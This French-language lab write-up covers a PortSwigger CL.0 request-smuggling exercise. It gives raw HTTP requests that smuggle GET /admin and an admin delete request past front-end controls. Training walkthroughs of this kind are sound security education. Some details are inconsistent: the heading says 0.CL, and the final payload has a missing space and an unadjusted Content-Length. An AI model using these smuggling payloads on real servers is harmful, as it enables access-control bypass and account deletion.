---
icon: right-left
---

# Smuggling via CL.0

### 0.CL request smuggling

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-0cl-request-smuggling" %}

#### **Résumé du laboratoire**

Dans ce scénario, on exploite une vulnérabilité de type **CL.0**, où le serveur back-end **ignore l’en-tête Content-Length** pour certains chemins. Cette incohérence permet d’injecter une seconde requête dans le corps d’une requête POST apparemment normale.

#### **Identification de l’endpoint vulnérable**

Après quelques tests, on constate que l’URL :

```
/resources/images/blog.svg
```

est traitée différemment par le back-end :\
même si _Content-Length_ est défini à zéro, le serveur récupère **tout le contenu fourni**, ce qui crée une fenêtre parfaite pour un smuggling basé sur CL.0.

#### **Injection d’une requête cachée**

On envoie d’abord une requête POST minimale pour confirmer le comportement :

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 0
```

Ensuite, on profite du fait que le back-end lit malgré tout le contenu pour lui **smuggler une deuxième requête**, ici destinée à atteindre le panneau d’administration :

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 26


GET /admin HTTP/1.1
Test: A
```

Le back-end interprète la partie injectée comme une requête indépendante et nous permet de contourner les restrictions du front-end.

<figure><img src="../../.gitbook/assets/{9411575B-E6DA-4D6E-8294-89DED4EF937F}.png" alt=""><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur carlos**

Une fois l’accès au panneau d’administration confirmé, on injecte une requête similaire pour déclencher l’action :

```http
/admin/delete?username=carlos
```

Ce qui donne :

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a4f004a03a25bdd80191c85004500ba.web-security-academy.net
Content-Length: 26


GET /admin/delete?username=carlosHTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{3358F308-5C09-41F5-BD7A-09A4E5E082BD}.png" alt=""><figcaption></figcaption></figure>
